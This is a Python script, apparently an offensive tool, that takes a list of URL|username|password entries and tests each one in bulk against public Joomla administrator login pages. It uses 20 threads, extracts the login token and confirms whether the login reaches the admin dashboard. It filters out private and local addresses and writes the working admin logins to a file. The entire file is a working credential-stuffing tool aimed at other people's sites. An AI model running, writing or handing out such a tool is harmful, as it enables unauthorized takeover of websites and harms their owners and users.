#!/usr/bin/env python3
"""
Joomla Admin Credential Mass Verifier
Author: hackergodd

Parses URL|user|pass format, POSTs to each Joomla login,
reports which creds give full admin access.
"""

import requests
import urllib3
import re
import sys
import time
import json
from concurrent.futures import ThreadPoolExecutor, as_completed

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

INPUT_FILE = sys.argv[1] if len(sys.argv) > 1 else '/root/.hermes/cache/documents/doc_addddfb77ea3_message.txt'
OUTPUT_FILE = '/home/backup/joomla_verified.txt'
FAIL_FILE = '/home/backup/joomla_failed.txt'
THREADS = 20
TIMEOUT = 12

# Skip patterns: unreachable hosts
SKIP_PATTERNS = [
    'localhost', '127.0.0.1', '192.168.', '10.', '172.16.', '172.17.',
    '172.18.', '172.19.', '172.20.', '172.21.', '172.22.', '172.23.',
    '172.24.', '172.25.', '172.26.', '172.27.', '172.28.', '172.29.',
    '172.30.', '172.31.', '0.0.0.0', 'glpi/', '8002/',
]

def should_skip(url):
    low = url.lower()
    for pat in SKIP_PATTERNS:
        if pat in low:
            return True
    if '[fail]' in low:
        return True
    return False

def parse_entries(filepath):
    entries = []
    seen = set()
    with open(filepath, 'r', errors='replace') as f:
        for line in f:
            line = line.strip()
            if not line or '|' not in line:
                continue
            parts = line.split('|')
            if len(parts) < 3:
                continue
            url, user, passwd = parts[0].strip(), parts[1].strip(), parts[2].strip()
            if not url or not user or not passwd:
                continue
            if passwd == '[fail]':
                continue
            if should_skip(url):
                continue
            # Dedup by url+user
            key = url + '|' + user
            if key in seen:
                continue
            seen.add(key)
            entries.append((url, user, passwd))
    return entries

def test_login(url, user, passwd):
    """Test a single Joomla login. Returns (success, detail)."""
    session = requests.Session()
    session.verify = False
    session.headers.update({
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept': 'text/html,application/xhtml+xml',
    })

    login_url = url  # already /administrator/index.php

    try:
        # Step 1: GET the login page to get cookies + token
        r = session.get(login_url, timeout=TIMEOUT, allow_redirects=True)
        if r.status_code == 404:
            return False, '404'
        if r.status_code == 403:
            return False, '403-blocked'
        if r.status_code >= 500:
            return False, '%d' % r.status_code

        # Extract security token (Joomla hidden field)
        token = None
        # Joomla 3.x+: <input type="hidden" name="token" value="...">
        m = re.search(r'name="([a-f0-9]{32})"\s+value="1"\s+', r.text)
        if m:
            token = m.group(1)
        else:
            m = re.search(r'<input[^>]*name="([a-f0-9]{32})"[^>]*>', r.text)
            if m:
                token = m.group(1)

        # Build login payload
        payload = {
            'username': user,
            'passwd': passwd,
            'lang': '',
            'option': 'com_login',
            'task': 'login',
            'return': '',
        }
        if token:
            payload[token] = '1'

        # Step 2: POST login
        r2 = session.post(login_url, data=payload, timeout=TIMEOUT,
                         allow_redirects=False)

        # Joomla redirects to /administrator/index.php on success (302)
        # On failure it returns 200 with login form + error message
        if r2.status_code in (301, 302, 303):
            loc = r2.headers.get('Location', '')
            # Success = redirect away from com_login
            if 'com_login' not in loc and 'com_login' not in str(r2.headers):
                # Follow redirect to confirm dashboard
                if loc.startswith('/'):
                    loc = url.rsplit('/administrator', 1)[0] + loc
                elif not loc.startswith('http'):
                    loc = url.rsplit('/administrator', 1)[0] + '/' + loc

                try:
                    r3 = session.get(loc if loc.startswith('http') else url,
                                    timeout=TIMEOUT, allow_redirects=True)
                    # Check for admin panel indicators
                    if r3.status_code == 200:
                        indicators = [
                            'com_cpanel', 'control panel', 'Quick Icons',
                            'administrator/components', 'Joomla!',
                            'cpanel', 'system-status', 'mod_quickicon',
                            'nav-header', 'sidebar', 'menubox',
                        ]
                        text_low = r3.text.lower()
                        hits = sum(1 for ind in indicators if ind.lower() in text_low)
                        if hits >= 2:
                            return True, 'ADMIN DASHBOARD CONFIRMED'
                        elif 'logout' in text_low and 'com_login' not in text_low:
                            return True, 'LOGGED IN (logout link found)'
                except:
                    pass
            return False, 'redirect-to-login'

        elif r2.status_code == 200:
            # Check for login error
            text = r2.text.lower()
            error_indicators = [
                'username and password do not match',
                'password do not match',
                'invalid',
                'incorrect',
                'failed',
                'denied',
                'do not match or you do not have an account',
            ]
            for err in error_indicators:
                if err in text:
                    return False, 'bad-creds'
            # If no error but still login form, likely failed
            if 'com_login' in text or 'passwd' in text:
                return False, 'login-form-returned'
            # Otherwise might be logged in
            if 'control panel' in text or 'cpanel' in text or 'quick icons' in text:
                return True, 'ADMIN DASHBOARD CONFIRMED'
            return False, 'unknown-200'

        elif r2.status_code == 403:
            return False, '403-waf'
        else:
            return False, 'http-%d' % r2.status_code

    except requests.exceptions.Timeout:
        return False, 'timeout'
    except requests.exceptions.ConnectionError as e:
        return False, 'conn-error'
    except Exception as e:
        return False, 'error:%s' % str(e)[:40]

def main():
    print("[*] Parsing credential file...")
    entries = parse_entries(INPUT_FILE)
    print("[*] %d unique entries (after filtering localhost/private/[fail])" % len(entries))
    print("[*] Starting mass verification with %d threads...\n" % THREADS)

    verified = []
    failed = []
    done = 0
    total = len(entries)

    with ThreadPoolExecutor(max_workers=THREADS) as pool:
        futures = {}
        for url, user, passwd in entries:
            f = pool.submit(test_login, url, user, passwd)
            futures[f] = (url, user, passwd)

        for future in as_completed(futures):
            url, user, passwd = futures[future]
            done += 1
            try:
                success, detail = future.result()
            except Exception as e:
                success, detail = False, 'exception'

            if success:
                verified.append((url, user, passwd, detail))
                print("[+] %d/%d HIT: %s | %s (%s)" %
                      (done, total, url, user, detail))
            else:
                failed.append((url, user, passwd, detail))
                if done % 100 == 0:
                    print("  [%d/%d] running... %d hits so far" %
                          (done, total, len(verified)))

    # Write results
    with open(OUTPUT_FILE, 'w') as f:
        f.write("# Joomla Admin Verified Logins - %s\n" %
                time.strftime('%Y-%m-%d %H:%M'))
        f.write("# Format: URL|USER|PASS|DETAIL\n\n")
        for url, user, passwd, detail in sorted(verified):
            f.write("%s|%s|%s|%s\n" % (url, user, passwd, detail))

    with open(FAIL_FILE, 'w') as f:
        for url, user, passwd, detail in sorted(failed):
            f.write("%s|%s|%s|%s\n" % (url, user, passwd, detail))

    print("\n" + "=" * 60)
    print("[*] COMPLETE")
    print("    Total tested:  %d" % total)
    print("    VERIFIED HITS: %d" % len(verified))
    print("    Failed:        %d" % len(failed))
    print("    Hits saved:    %s" % OUTPUT_FILE)
    print("    Fails saved:   %s" % FAIL_FILE)
    print("=" * 60)

    if verified:
        print("\n[+] WORKING ADMIN LOGINS:")
        for url, user, passwd, detail in sorted(verified):
            print("    %s | %s | %s" % (url, user, passwd))

if __name__ == '__main__':
    main()
